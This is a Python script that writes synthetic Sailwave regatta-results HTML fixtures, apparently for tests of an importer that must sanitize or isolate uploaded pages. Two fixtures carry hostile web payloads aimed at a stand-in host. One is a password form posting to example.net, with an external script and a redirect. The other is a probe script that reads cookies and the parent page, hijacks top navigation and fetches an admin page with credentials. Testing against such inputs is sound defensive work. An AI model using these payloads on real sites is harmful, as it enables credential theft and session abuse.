#!/usr/bin/env python3
"""Generate the synthetic Sailwave-style fixtures in this folder.

Everything here is invented: event, venue, people, scores, styles and scripts. The markup
follows the structure Sailwave's published templates use (class names, column groups,
race links, the "final/provisional as of" line), which the checks look for.

Run: python3 tests/fixtures/generate.py
"""
import os

OUT = os.path.dirname(os.path.abspath(__file__))

SKIPPERS = ["Alex Example", "Sam Sample", "Robin Placeholder", "Chris Testsailor", "Jo Fictional", "Pat Imaginary"]
CREW = ["Kim Dummy", "Lee Mockup", "Max Stand-in", "Noa Synthetic", "Ola Fake", "Ray Invented"]


def fleet_block(fid, name, races, entries=4):
    cols = "".join('<col class="race" />\n' for _ in range(races))
    heads = "".join('<th><a class="racelink" href="#r%d%s">R%d</a></th>\n' % (r + 1, fid, r + 1) for r in range(races))
    rows = ""
    for i in range(entries):
        cells = "".join("<td>%s</td>\n" % ("(%d.0)" % (i + 3) if r == 0 and i > 1 else "%d.0" % (i + 1)) for r in range(races))
        cls = "odd" if i % 2 == 0 else "even"
        ordinal = ["1st", "2nd", "3rd", "4th"][i]
        rows += ('<tr class="%s summaryrow">\n<td>%s</td>\n<td>%s</td>\n<td>Example Class</td>\n<td>USA %d</td>\n'
                 '<td>%s</td>\n<td>%s</td>\n<td>1</td>\n%s<td>%d.0</td>\n<td>%d.0</td>\n</tr>\n'
                 % (cls, ordinal, name[:3].upper(), 100 + i, SKIPPERS[i], CREW[i], cells, 10 + i, 8 + i))
    summary = ('<h3 class="summarytitle" id="summary%s">%s Fleet</h3>\n'
               '<div class="caption summarycaption">Sailed: %d, Discards: 0, To count: %d, Rating system: Example, Entries: %d, Scoring system: Example</div>\n'
               '<table class="summarytable" cellspacing="0" cellpadding="0" border="0">\n'
               '<colgroup span="%d">\n<col class="rank" />\n<col class="fleet" />\n<col class="class" />\n<col class="sailno" />\n'
               '<col class="helmname" />\n<col class="crewname" />\n<col class="rating" />\n%s<col class="total" />\n<col class="nett" />\n</colgroup>\n'
               '<thead>\n<tr class="titlerow">\n<th>Rank</th>\n<th>Fleet</th>\n<th>Class</th>\n<th>SailNo</th>\n<th>Skipper</th>\n<th>Crew</th>\n<th>Rating</th>\n%s<th>Total</th>\n<th>Nett</th>\n</tr>\n</thead>\n'
               '<tbody>\n%s</tbody>\n</table>\n'
               % (fid, name, races, races, entries, 9 + races, cols, heads, rows))
    race_tables = ""
    for r in range(races):
        body = ""
        for i in range(entries):
            body += ('<tr class="%s racerow">\n<td>%d</td>\n<td>%s</td>\n<td>Example Class</td>\n<td>USA %d</td>\n<td>%s</td>\n<td>%s</td>\n<td>1</td>\n'
                     '<td>1000</td>\n<td>1%02d%d</td>\n<td>0:3%d:00</td>\n<td>0:3%d:00</td>\n<td>%d.0</td>\n</tr>\n'
                     % ("odd" if i % 2 == 0 else "even", i + 1, name[:3].upper(), 100 + i, SKIPPERS[i], CREW[i], r, i, i, i, i + 1))
        race_tables += ('<h3 class="racetitle" id="r%d%s">R%d - %s Fleet&nbsp;-&nbsp;6/12/27</h3>\n'
                        '<div class="caption racecaption">\nStart: Start 1, Finishes: Finish time, Time: 1000\n</div>\n'
                        '<table class="racetable" cellspacing="0" cellpadding="0" border="0">\n'
                        '<colgroup span="12">\n<col class="rank" />\n<col class="fleet" />\n<col class="class" />\n<col class="sailno" />\n<col class="helmname" />\n<col class="crewname" />\n'
                        '<col class="rating" />\n<col class="start" />\n<col class="finish" />\n<col class="elapsed" />\n<col class="corrected" />\n<col class="points" />\n</colgroup>\n'
                        '<thead>\n<tr class="titlerow">\n<th>Rank</th>\n<th>Fleet</th>\n<th>Class</th>\n<th>SailNo</th>\n<th>Skipper</th>\n<th>Crew</th>\n<th>Rating</th>\n'
                        '<th>Start</th>\n<th>Finish</th>\n<th>Elapsed</th>\n<th>Corrected</th>\n<th>Points</th>\n</tr>\n</thead>\n<tbody>\n%s</tbody>\n</table>\n'
                        % (r + 1, fid, r + 1, name, body))
    return summary, race_tables


def body(races, status, include_header):
    sums, racs = "", ""
    for fid, name in (("alpha", "Alpha"), ("bravo", "Bravo")):
        s, r = fleet_block(fid, name, races)
        sums += s
        racs += r
    status_line = ('<h3 class="seriestitle">Results are %s as of  9:30 on June 12, 2027</h3>\n' % status) if status else ""
    return ("<style>\ndiv.applicant-break {page-break-after:always;}\n</style>\n" + status_line + sums + racs)


STYLE = """<style type="text/css">
body {font: 80% arial, sans-serif; text-align: center;}
table {text-align: left; margin: 0 auto 30px auto; border-collapse: collapse; border: 1px #999 solid;}
td, th {padding: 4px; border: 1px #999 solid;}
.caption {padding: 5px; text-align: center; border: 0; font-weight: bold;}
th {background-color: #ddd;}
</style>"""

# A stand-in for Sailwave's highlight script: invented, but loads jQuery from a public CDN as Sailwave does.
SCRIPT = """<script src="https://ajax.googleapis.com/ajax/libs/jquery/2.1.3/jquery.min.js"></script>
<script>
$(document).ready(function () {
  $('.summarytable tr.summaryrow td:nth-child(8)').css('background', '#ffd700');
});
</script>"""


def page(title, h1, h2, inner, v2, charset="ISO-8859-1", extra_head=""):
    head = ('<!doctype html>\n<html lang="en-US">\n<head>\n<meta http-equiv="Content-Type" content="text/html;charset=%s"/>\n'
            '<meta name="viewport" content="width=device-width">\n<title>%s</title>\n%s\n%s\n%s\n</head>\n' % (charset, title, STYLE, SCRIPT, extra_head))
    if v2:
        top = ('<body>\n<header>\n</header>\n<table class="headertable" cellspacing="0" width="100%%" cellpadding="0" border="0">\n<tbody>\n'
               '<tr>\n<td width="30%%">\n</td>\n<td width="40%%" align="center">\n<h1>%s</h1>\n<h2>%s</h2>\n</td>\n<td width="30%%">\n</td>\n</tr>\n</tbody>\n</table>\n'
               '<div id="wrap">\n<div style="clear:both;"></div>\n' % (h1, h2))
    else:
        top = '<body>\n<header>\n</header>\n<div id="wrap">\n<h1>%s</h1>\n<h2>%s</h2>\n<div style="clear:both;"></div>\n' % (h1, h2)
    tail = ('\n<p>Sailwave Scoring Software (synthetic fixture)<br /><a href="https://www.sailwave.com">www.sailwave.com</a></p>\n'
            '</div>\n<footer>\n</footer>\n</body>\n</html>\n')
    return head + top + inner + tail


def write(name, text, encoding="latin-1"):
    with open(os.path.join(OUT, name), "wb") as fh:
        fh.write(text.encode(encoding))


EVENT, VENUE = "Example Regatta 2027", "Marina Café Park"

write("results-v2.html", page("Sailwave results for %s at %s" % (EVENT, VENUE), EVENT, VENUE, body(3, "final", True), True))
write("results.html", page("Sailwave results for %s at %s" % (EVENT, VENUE), EVENT, VENUE, body(3, "final", False), False))
write("results-provisional.html", page("Sailwave results for %s at %s" % (EVENT, VENUE), EVENT, VENUE, body(2, "provisional", True), True))
write("results-v2-other-event.html", page("Sailwave results for Another Cup 2027 at Elsewhere Bay", "Another Cup 2027", "Elsewhere Bay", body(3, "final", True), True))
write("blog.html", STYLE.replace("body {font: 80% arial, sans-serif; text-align: center;}\n", "") + "\n" + body(3, "final", False).replace("rank1", "rank"))
write("saved-page.html", "<!DOCTYPE html>\n<!-- saved from url=(0040)file:///tmp/example.htm -->\n"
      + page("Sailwave results for %s at %s" % (EVENT, VENUE), EVENT, VENUE, body(3, "final", True), True, "windows-1252")[len("<!doctype html>\n"):])
write("evil-extras.html", page("Sailwave results for %s at %s" % (EVENT, VENUE), EVENT, VENUE,
      body(3, "final", True) + '<form action="https://example.net/collect"><input name="pw"></form><iframe src="https://example.net/x"></iframe>',
      True, extra_head='<script src="https://scripts.example.net/x.js"></script><meta http-equiv="refresh" content="0;url=https://example.net/">'))
PROBE = """<script>
(function () {
  var out = [];
  function t(name, fn) { try { out.push(name + ': READ ' + fn()); } catch (e) { out.push(name + ': BLOCKED (' + e.name + ')'); } }
  t('parent.document', function () { return parent.document.title; });
  t('top.location', function () { return top.location.href; });
  t('document.cookie', function () { return document.cookie; });
  t('localStorage', function () { return localStorage.length; });
  t('top navigation', function () { if (top === window) { return 'skipped (opened on its own)'; } top.location = 'https://example.net/'; return 'navigated'; });
  function show() { var p = document.createElement('pre'); p.id = 'probe'; p.textContent = out.join('\\n'); document.body.appendChild(p); document.title = 'probe done'; }
  fetch('/administrator/index.php', { credentials: 'include' })
    .then(function (r) { return r.text(); }).then(function (x) { out.push('fetch admin page: READ ' + x.length + ' bytes'); })
    .catch(function (e) { out.push('fetch admin page: BLOCKED (' + e.name + ')'); })
    .then(show);
})();
</script>"""
write("isolation-probe.html", page("Sailwave results for Probe Cup 2027 at Probe Bay", "Probe Cup 2027", "Probe Bay", body(2, "final", True) + PROBE, True))
write("not-sailwave.html", "<!doctype html><html><head><title>Club newsletter</title></head><body><h1>Hello</h1><table><tr><td>Not results</td></tr></table></body></html>", "utf-8")
write("binary.bin", "\x00\x01\x02PK\x03\x04 not html", "latin-1")
print("fixtures written to", OUT)
